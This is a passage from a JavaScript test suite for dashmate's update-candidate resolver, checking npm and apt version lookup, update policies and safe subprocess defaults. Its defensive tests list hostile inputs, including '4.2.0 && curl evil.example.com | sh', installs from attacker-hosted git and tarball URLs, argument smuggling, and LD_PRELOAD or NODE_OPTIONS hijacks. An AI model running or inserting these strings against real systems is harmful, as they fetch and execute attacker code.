      it(`should reject invalid npm config registry ${JSON.stringify(npmOutput)} without falling back to public npm`, async () => {
        runCommand.withArgs(NPM_PATH).resolves(`${npmOutput}\n`);

        const candidate = await resolveNpm({ registryUrl: null, env: {} });

        expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
        expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_INVALID);
        expect(candidate.installableVersion).to.be.null();
        expect(candidate.details.registryUrl).to.be.null();
        expect(candidate.details.registryUrlSource).to.equal('npm-config');
        expect(candidate.details.registryUrlIgnored).to.equal('invalid-registry-url');
        expect(candidate.message).to.not.include('secret');
        expect(fetchJson).to.have.not.been.called();
      });
    });

    it('should use the public registry when npm config reports it', async () => {
      const candidate = await resolveNpm({ registryUrl: null, env: {} });

      expect(fetchJson).to.have.been.calledOnceWith(`${REGISTRY_URL}/dashmate/latest`);
      expect(candidate.details.registryUrlSource).to.equal('npm-config');
      expect(candidate.details.registryUrl).to.equal(`${REGISTRY_URL}/`);
    });

    [
      'http://npm.internal.example.com',
      'file:///tmp/registry',
      'https://user:password@npm.internal.example.com',
      'not a url',
      // eslint-disable-next-line no-script-url
      'javascript:alert(1)',
    ].forEach((configured) => {
      it(`should refuse lookup with ${JSON.stringify(configured)} as a registry`, async () => {
        const candidate = await resolveNpm({
          registryUrl: null,
          env: { npm_config_registry: configured },
        });

        expect(fetchJson).to.have.not.been.called();
        expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
        expect(candidate.details.registryUrlSource).to.equal('environment');
        expect(candidate.details.registryUrlIgnored).to.equal('invalid-registry-url');
      });
    });
  });

  describe('version validation', () => {
    // Whatever the registry answers ends up as `dashmate@<version>` on an npm command line,
    // where npm treats these specifiers as places to install code from rather than versions
    const injectionVectors = [
      'git+https://evil.example.com/dashmate.git',
      'git+ssh://git@evil.example.com/dashmate.git#4.2.0',
      'file:../../../tmp/dashmate',
      'npm:evil-package@latest',
      'https://evil.example.com/dashmate-4.2.0.tgz',
      'http://evil.example.com/x.tgz',
      '4.2.0 && curl evil.example.com | sh',
      '--registry=https://evil.example.com',
      '@evil/dashmate@4.2.0',
      'latest',
      '*',
      '>=4.2.0',
      '01.2.3',
      '4.2',
      ' 4.2.0',
      '4.2.0 ',
      '4.2.0\t',
      '4.2.0\u0000',
      '4.2.0\u001b[31m',
      '4.2.0\nnpm install evil',
      '4.2.0\u202e',
    ];

    injectionVectors.forEach((vector) => {
      it(`should reject ${JSON.stringify(vector)} instead of treating it as a version`, async () => {
        fetchJson.resolves({
          status: FETCH_STATUS.OK,
          body: { name: 'dashmate', version: vector },
        });

        const candidate = await resolveNpm();

        expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
        expect(candidate.reason).to.equal(CANDIDATE_REASON.INVALID_VERSION);
        expect(candidate.candidateVersion).to.be.null();
        expect(candidate.installableVersion).to.be.null();
      });
    });

    it('should never let a rejected version reach the message it prints', async () => {
      fetchJson.resolves({
        status: FETCH_STATUS.OK,
        body: { name: 'dashmate', version: '4.2.0\u001b[2J\u0007\u202edrop' },
      });

      const candidate = await resolveNpm();

      // eslint-disable-next-line no-control-regex
      expect(/[\u0000-\u001f\u007f-\u009f\u202a-\u202e]/.test(candidate.message)).to.be.false();
      expect(candidate.message).to.have.string('4.2.0[2Jdrop');
    });

    it('should reject a version field that is not text without coercing it', async () => {
      // Coercing a value shaped like this to a string throws, and that throw would escape
      // through the very diagnostic meant to explain the rejection
      fetchJson.resolves({
        status: FETCH_STATUS.OK,
        body: { name: 'dashmate', version: { toString: 'not a function' } },
      });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.INVALID_VERSION);
      expect(candidate.message).to.have.string('[unprintable]');
    });

    it('should reject a version apt reports that is not a Debian version', async () => {
      aptOffers('git+https://evil.example.com/dashmate.git');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.APT_OUTPUT_MALFORMED);
      expect(candidate.candidateVersion).to.be.null();
      expect(candidate.packageVersion).to.be.null();
    });

    it('should report unknown when the running version cannot be compared', async () => {
      const candidate = await resolveNpm({ currentVersion: 'not-a-version' });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.CURRENT_VERSION_INVALID);
      expect(fetchJson).to.have.not.been.called();
    });
  });

  describe('channels that cannot be asked', () => {
    [INSTALL_METHODS.TARBALL, INSTALL_METHODS.UNKNOWN].forEach((method) => {
      it(`should report unknown for a ${method} install rather than guessing a version`, async () => {
        const candidate = await resolveUpdateCandidate({
          installMethod: detection(method),
          currentVersion: CURRENT_VERSION,
          platform: 'linux',
          env: {},
          runCommand,
          fetchJson,
        });

        expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
        expect(candidate.reason).to.equal(CANDIDATE_REASON.UNSUPPORTED_INSTALL_METHOD);
        expect(candidate.method).to.equal(method);
        expect(candidate.updateInstructions).to.equal('update instructions');
        expect(runCommand).to.have.not.been.called();
        expect(fetchJson).to.have.not.been.called();
      });
    });

    [
      { hasBinPathEnv: true, hasUpdateInstructionsEnv: true },
      { debPackageConfirmed: false },
      { hasUpdateInstructionsEnv: true, debPackageConfirmed: null },
    ].forEach((evidence) => {
      it(`should separate an ambiguous install from one with no channel: ${JSON.stringify(evidence)}`, async () => {
        // A caller acting on non-interactive consent must refuse this case: the host may hold
        // more than one dashmate, so an upgrade could patch the copy that is not running
        const candidate = await resolveUpdateCandidate({
          installMethod: detection(INSTALL_METHODS.UNKNOWN, evidence),
          currentVersion: CURRENT_VERSION,
          platform: 'linux',
          env: {},
          runCommand,
          fetchJson,
        });

        expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
        expect(candidate.reason).to.equal(CANDIDATE_REASON.AMBIGUOUS_INSTALL_METHOD);
      });
    });

    it('should carry the detection evidence so a caller can report which install it decided about', async () => {
      const candidate = await resolveDeb({
        installMethod: detection(INSTALL_METHODS.DEB, { packageRootDir: '/usr/lib/dashmate' }),
      });

      expect(candidate.details.installMethodEvidence.packageRootDir).to.equal('/usr/lib/dashmate');
    });
  });

  describe('install method detection', () => {
    it('should detect the install method when a caller does not supply one', async function it() {
      const detect = this.sinon.stub().resolves(detection(INSTALL_METHODS.NPM, { npmGlobalPrefix: '/usr/local' }));

      const candidate = await resolveUpdateCandidate({
        currentVersion: CURRENT_VERSION,
        platform: 'linux',
        env: {},
        detect,
        runCommand,
        fetchJson,
        registryUrl: REGISTRY_URL,
      });

      expect(detect).to.have.been.calledOnceWith({ platform: 'linux', env: {} });
      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.method).to.equal(INSTALL_METHODS.NPM);
    });

    it('should not detect again when a caller supplies a detection', async function it() {
      // Detection costs a dpkg probe, and a second one could disagree with the first
      const detect = this.sinon.stub().resolves(detection(INSTALL_METHODS.DEB));

      await resolveNpm({ detect });

      expect(detect).to.have.not.been.called();
    });

    it('should report unknown rather than throw when detection fails', async function it() {
      const detect = this.sinon.stub().rejects(new Error('dpkg exploded'));

      const candidate = await resolveUpdateCandidate({
        currentVersion: CURRENT_VERSION,
        platform: 'linux',
        env: {},
        detect,
        runCommand,
        fetchJson,
      });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.RESOLUTION_FAILED);
    });
  });

  describe('never throwing', () => {
    it('should report unknown rather than throw when a seam throws', async () => {
      fetchJson.throws(new Error('exploded'));

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.RESOLUTION_FAILED);
      expect(candidate.candidateVersion).to.be.null();
    });

    [null, undefined, 42, 'a string', { code: 'ENOENT' }].forEach((thrown) => {
      it(`should report unknown rather than throw when a seam throws ${String(JSON.stringify(thrown))}`, async () => {
        // Nothing that handles a failure may assume it was handed an Error: a rejected promise
        // carries whatever the thrower chose, and reading .message off null throws in the very
        // handler whose job is to stop this from throwing. Raw functions rather than stubs,
        // because a stub asked to throw undefined returns instead.
        const candidate = await resolveNpm({
          fetchJson: () => {
            throw thrown;
          },
        });

        expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
        expect(candidate.reason).to.equal(CANDIDATE_REASON.RESOLUTION_FAILED);
      });

      it(`should report unknown rather than throw when a seam rejects with ${String(JSON.stringify(thrown))}`, async () => {
        const candidate = await resolveNpm({ fetchJson: () => Promise.reject(thrown) });

        expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
        expect(candidate.reason).to.equal(CANDIDATE_REASON.RESOLUTION_FAILED);
      });

      it(`should report unknown rather than throw when apt rejects with ${String(JSON.stringify(thrown))}`, async () => {
        const candidate = await resolveDeb({ runCommand: () => Promise.reject(thrown) });

        expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
        expect(candidate.candidateVersion).to.be.null();
      });
    });

    it('should report unknown rather than throw when its own options cannot be read', async () => {
      const candidate = await resolveUpdateCandidate({
        installMethod: detection(INSTALL_METHODS.NPM),
        get currentVersion() {
          throw new Error('exploded');
        },
      });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.RESOLUTION_FAILED);
    });
  });

  describe('production defaults', () => {
    describe('subprocess options', () => {
      it('should spawn with an allowlisted environment, no shell, and bounds', () => {
        const options = commandOptions(1234);

        expect(options.env).to.deep.equal({
          PATH: '/usr/sbin:/usr/bin:/sbin:/bin',
          LC_ALL: 'C',
          LANG: 'C',
          DEBIAN_FRONTEND: 'noninteractive',
        });
        expect(options.timeout).to.equal(1234);
        expect(options.maxBuffer).to.equal(1024 * 1024);
        expect(options.windowsHide).to.be.true();
        expect(options).to.not.have.property('shell');
      });

      it('should not pass the caller environment through to apt', function it() {
        // APT_CONFIG alone can relocate the sources apt reads and turn off authentication, so
        // the environment is built rather than inherited
        this.sinon.stub(process, 'env').value({
          APT_CONFIG: '/tmp/evil.conf',
          NODE_OPTIONS: '--require /tmp/evil.js',
          LD_PRELOAD: '/tmp/evil.so',
          PATH: '/tmp/evil/bin',
        });

        const { env } = commandOptions(1000);

        expect(env).to.not.have.property('APT_CONFIG');
        expect(env).to.not.have.property('NODE_OPTIONS');
        expect(env).to.not.have.property('LD_PRELOAD');
        expect(env.PATH).to.equal('/usr/sbin:/usr/bin:/sbin:/bin');
      });

      it('should run commands through execFile with those options', async function it() {
        const execFile = this.sinon.stub().resolves({ stdout: 'out', stderr: '' });

        const stdout = await defaultRunCommand('/usr/bin/apt-cache', ['policy'], {
          timeout: 4321,
          execFile,
        });

        expect(stdout).to.equal('out');

        const [file, args, options] = execFile.firstCall.args;

        expect(file).to.equal('/usr/bin/apt-cache');
        expect(args).to.deep.equal(['policy']);
        expect(options).to.deep.equal(commandOptions(4321));
      });

      it('should pass an explicit allowlisted env through defaultRunCommand when supplied', async function it() {
        const execFile = this.sinon.stub().resolves({ stdout: 'https://registry.npmjs.org/\n', stderr: '' });
        const customEnv = {
          PATH: '/opt/node/bin:/usr/sbin:/usr/bin:/sbin:/bin',
          LANG: 'C',
          LC_ALL: 'C',
          HOME: '/home/dash',
        };

        await defaultRunCommand(NPM_PATH, ['config', 'get', 'registry'], {
          timeout: 5000,
          env: customEnv,
          execFile,
        });

        const [, , options] = execFile.firstCall.args;

        expect(options).to.deep.equal({
          ...commandOptions(5000),
          env: customEnv,
        });
        expect(options.env).to.not.equal(customEnv);
      });
    });

    describe('registry request', () => {
      let fetchStub;

      beforeEach(function beforeEach() {
        fetchStub = this.sinon.stub(globalThis, 'fetch');
      });

      it('should read a JSON document', async () => {
        fetchStub.resolves(jsonResponse({ name: 'dashmate', version: '4.2.0' }));

        const response = await defaultFetchJson('https://registry.npmjs.org/dashmate/latest');

        expect(response.status).to.equal(FETCH_STATUS.OK);
        expect(response.body.version).to.equal('4.2.0');
      });

      it('should bound the request in time', async () => {
        fetchStub.resolves(jsonResponse({ version: '4.2.0' }));

        await defaultFetchJson('https://registry.npmjs.org/dashmate/latest');

        const [, options] = fetchStub.firstCall.args;

        expect(options.signal).to.be.an.instanceof(AbortSignal);
      });

      it('should report a transport failure rather than throwing', async () => {
        fetchStub.rejects(new TypeError('fetch failed'));

        const response = await defaultFetchJson('https://registry.npmjs.org/dashmate/latest');

        expect(response.status).to.equal(FETCH_STATUS.NETWORK_ERROR);
      });

      it('should report an error status and release the connection', async () => {
        const { response, counters } = streamingResponse({ init: { status: 429 } });

        fetchStub.resolves(response);

        const answer = await defaultFetchJson('https://registry.npmjs.org/dashmate/latest');

        expect(answer.status).to.equal(FETCH_STATUS.HTTP_ERROR);
        expect(answer.statusCode).to.equal(429);
        expect(counters.cancelled).to.be.true();
      });

      it('should refuse a body whose declared size exceeds the cap without reading it', async () => {
        const { response, counters } = streamingResponse({
          chunkCount: 1024,
          init: { headers: { 'content-length': String(8 * 1024 * 1024) } },
        });

        fetchStub.resolves(response);

        const answer = await defaultFetchJson('https://registry.npmjs.org/dashmate/latest');

        expect(answer.status).to.equal(FETCH_STATUS.TOO_LARGE);
        // a stream fills its first buffer on construction, so anything beyond that would be
        // this module reading a body it had already decided to refuse
        expect(counters.pulls).to.be.at.most(1);
        expect(counters.cancelled).to.be.true();
      });

      it('should stop reading a body that exceeds the cap while it streams', async () => {
        // The declared size is only a hint, so an undeclared body is measured as it arrives
        const { response, counters } = streamingResponse({ chunkCount: 1024 });

        fetchStub.resolves(response);

        const answer = await defaultFetchJson('https://registry.npmjs.org/dashmate/latest');

        expect(answer.status).to.equal(FETCH_STATUS.TOO_LARGE);
        expect(counters.pulls).to.be.at.most(64);
        expect(counters.cancelled).to.be.true();
      });

      it('should report a body that is not JSON', async () => {
        fetchStub.resolves(jsonResponse('<html>not json</html>'));

        const answer = await defaultFetchJson('https://registry.npmjs.org/dashmate/latest');

        expect(answer.status).to.equal(FETCH_STATUS.MALFORMED);
      });
    });
  });
});

describe('unattended update candidates', () => {
  const currentVersion = '5.2.0';

  for (const [policy, version] of [['patch', '5.2.1'], ['minor', '5.3.0'], ['major', '6.0.0']]) {
    it(`should select ${version} for npm policy ${policy} from one versions lookup`, async () => {
      const runCommand = sinon.stub().resolves('["6.0.0","5.3.0","5.2.1","5.2.2-rc.1","5.1.9"]');
      const candidate = await resolveUpdateCandidate({
        currentVersion,
        policy,
        platform: 'linux',
        installMethod: detection(INSTALL_METHODS.NPM, { npmGlobalPrefix: NPM_PREFIX }),
        registryUrl: REGISTRY_URL,
        nodeExecPath: NODE_EXEC_PATH,
        pathExists: async () => true,
        runCommand,
        fetchJson: async () => { throw new Error('The dist-tag cannot implement a policy'); },
      });
      expect(candidate.installableVersion).to.equal(version);
      expect(candidate.details.newerOutsidePolicy).to.equal(policy === 'major' ? null : '6.0.0');
      expect(runCommand.firstCall.args[1]).to.deep.equal([
        'view', 'dashmate', 'versions', '--json', '--registry', `${REGISTRY_URL}/`,
      ]);
      expect(runCommand.firstCall.args[2].timeout).to.be.at.least(15000);
      expect(runCommand.callCount).to.equal(1);
    });
  }

  const aptPolicy = [
    'dashmate:',
    '  Installed: 5.2.0-1',
    '  Candidate: 6.0.0-1',
    '  Version table:',
    '     6.0.0-1 900',
    '        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages',
    '     1:5.1.9-1 700',
    '        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages',
    '     5.2.3-1 600',
    '        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages',
    '        500 https://other.invalid/dashmate stable/main amd64 Packages',
    '     5.2.2-1 300',
    '        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages',
    '     5.2.1-1 500',
    '        100 /var/lib/dpkg/status',
    '        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages',
    ' *** 5.2.0-1 400',
    '        100 /var/lib/dpkg/status',
  ].join('\n');

  for (const hold of ['ii ', 'hi ', '', null]) {
    it(`should respect apt source trust, app version, pin priority and hold status ${JSON.stringify(hold)}`, async () => {
      const runCommand = sinon.stub().rejects(new Error('Unexpected command'));
      runCommand.withArgs(APT_CACHE_PATH).resolves(aptPolicy);
      if (hold !== null) {
        runCommand.withArgs(DPKG_QUERY_PATH).resolves(hold);
      }
      runCommand.withArgs(DPKG_PATH, ['--compare-versions', '5.2.1-1', 'gt', '5.2.0-1']).resolves('');
      runCommand.withArgs(DPKG_PATH, ['--compare-versions', '6.0.0-1', 'gt', '5.2.0-1']).resolves('');
      const candidate = await resolveUpdateCandidate({
        currentVersion,
        policy: 'patch',
        platform: 'linux',
        installMethod: detection(INSTALL_METHODS.DEB),
        runCommand,
      });
      expect(candidate.details.newerOutsidePolicy).to.equal('6.0.0');
      expect(candidate.state).to.equal(hold === 'ii ' ? 'update-available' : 'unknown');
      expect(candidate.installableVersion).to.equal(hold === 'ii ' ? '5.2.1' : null);
    });
  }

  for (const [policy, expected] of [['minor', '5.3.0'], ['major', '6.0.0']]) {
    it(`should resolve the apt candidate selected by ${policy} policy`, async () => {
      const table = aptPolicy.replace(
        '     1:5.1.9-1 700',
        '     5.3.0-1 500\n        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages\n     1:5.1.9-1 700',
      );
      const runCommand = sinon.stub().rejects(new Error('Unexpected command'));
      runCommand.withArgs(APT_CACHE_PATH).resolves(table);
      runCommand.withArgs(DPKG_QUERY_PATH).resolves('ii ');
      for (const version of ['5.2.1-1', '5.3.0-1', '6.0.0-1']) {
        runCommand.withArgs(DPKG_PATH, ['--compare-versions', version, 'gt', '5.2.0-1']).resolves('');
      }
      runCommand.withArgs(DPKG_PATH, ['--compare-versions', '5.2.1-1', 'gt', '5.3.0-1']).rejects(execError(1));
      const candidate = await resolveUpdateCandidate({
        currentVersion, policy, platform: 'linux', installMethod: detection(INSTALL_METHODS.DEB), runCommand,
      });
      expect(candidate.installableVersion).to.equal(expected);
      expect(candidate.details.newerOutsidePolicy).to.equal(policy === 'minor' ? '6.0.0' : null);
    });
  }
});

describe('automatic update policy edge cases', () => {
  const npmOptions = {
    platform: 'linux',
    registryUrl: REGISTRY_URL,
    nodeExecPath: NODE_EXEC_PATH,
    pathExists: async () => true,
    installMethod: detection(INSTALL_METHODS.NPM, { npmGlobalPrefix: NPM_PREFIX }),
  };
  const aptOptions = { platform: 'linux', installMethod: detection(INSTALL_METHODS.DEB) };

  for (const [payload, expected] of [
    ['[]', 'up-to-date'],
    ['{}', 'unknown'],
    ['"5.2.1"', 'unknown'],
    ['invalid json', 'unknown'],
    ['["5.2.1","npm:other@1.0.0"]', 'unknown'],
    [execError('E404'), 'unknown'],
    [execError('E401'), 'unknown'],
    [execError('ETIMEDOUT'), 'unknown'],
  ]) {
    it(`should handle npm versions lookup result ${String(payload)} as ${expected}`, async () => {
      const runCommand = typeof payload === 'string'
        ? sinon.stub().resolves(payload) : sinon.stub().rejects(payload);
      const candidate = await resolveUpdateCandidate({
        ...npmOptions, policy: 'patch', currentVersion: '5.2.0', runCommand,
      });
      expect(candidate.state).to.equal(expected);
      expect(candidate.installableVersion).to.equal(null);
    });
  }

  it('should refuse automatic npm prereleases even on the installed prerelease line', async () => {
    const runCommand = sinon.stub().resolves('["5.2.0-rc.2","5.2.1-rc.1","6.0.0-rc.1"]');
    const candidate = await resolveUpdateCandidate({
      ...npmOptions, policy: 'major', currentVersion: '5.2.0-rc.1', runCommand,
    });
    expect(candidate.installableVersion).to.equal(null);
  });

  it('should report an available final npm release outside policy without offering a prerelease', async () => {
    const runCommand = sinon.stub().resolves('["5.2.1-rc.1","5.3.0","6.0.0","7.0.0-dev.1"]');
    const candidate = await resolveUpdateCandidate({
      ...npmOptions, policy: 'patch', currentVersion: '5.2.0', runCommand,
    });
    expect(candidate.state).to.equal('up-to-date');
    expect(candidate.details.newerOutsidePolicy).to.equal('6.0.0');
  });

  it('should ignore APT prereleases from the testing suite', async () => {
    const runCommand = sinon.stub().rejects(new Error('Unexpected command'));
    const row = '5.2.1~rc.1-1';
    runCommand.withArgs(APT_CACHE_PATH).resolves(policyOutput(row, '5.2.0-1'));
    runCommand.withArgs(DPKG_QUERY_PATH).resolves('ii ');
    runCommand.withArgs(DPKG_PATH, ['--compare-versions', row, 'gt', '5.2.0-1']).resolves('');
    const candidate = await resolveUpdateCandidate({
      ...aptOptions, policy: 'patch', currentVersion: '5.2.0', runCommand,
    });
    expect(candidate.state).to.equal('up-to-date');
    expect(candidate.details.newerOutsidePolicy).to.equal(null);
  });

  it('should offer an apt rebuild and settle equal pin priorities with dpkg ordering', async () => {
    const runCommand = sinon.stub().rejects(new Error('Unexpected command'));
    const table = policyOutput('5.2.0-2', '5.2.0-1').replace(
      '     5.2.0-2 500',
      '     5.2.0-3 500\n        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages\n     5.2.0-2 500',
    );
    runCommand.withArgs(APT_CACHE_PATH).resolves(table);
    runCommand.withArgs(DPKG_QUERY_PATH).resolves('ii ');
    runCommand.withArgs(DPKG_PATH, ['--compare-versions', '5.2.0-2', 'gt', '5.2.0-3']).rejects(execError(1));
    runCommand.withArgs(DPKG_PATH, ['--compare-versions', '5.2.0-2', 'gt', '5.2.0-1']).resolves('');
    runCommand.withArgs(DPKG_PATH, ['--compare-versions', '5.2.0-3', 'gt', '5.2.0-1']).resolves('');
    const candidate = await resolveUpdateCandidate({
      ...aptOptions, policy: 'patch', currentVersion: '5.2.0', runCommand,
    });
    expect(candidate.reason).to.equal('package-rebuild-available');
    expect(candidate.packageVersion).to.equal('5.2.0-3');
  });

  it('should report a newer apt release outside patch policy and refuse a nonpositive source', async () => {
    const runCommand = sinon.stub().rejects(new Error('Unexpected command'));
    const table = policyOutput('5.3.0-1', '5.2.0-1').replace(
      ' *** 5.2.0-1 100',
      '     5.2.1-1 1000\n        -1 https://apt.services.dash.org/dashmate stable/main amd64 Packages\n *** 5.2.0-1 100',
    );
    runCommand.withArgs(APT_CACHE_PATH).resolves(table);
    runCommand.withArgs(DPKG_PATH, ['--compare-versions', '5.3.0-1', 'gt', '5.2.0-1']).resolves('');
    const candidate = await resolveUpdateCandidate({
      ...aptOptions, policy: 'patch', currentVersion: '5.2.0', runCommand,
    });
    expect(candidate.state).to.equal('up-to-date');
    expect(candidate.details.newerOutsidePolicy).to.equal('5.3.0');
  });
});
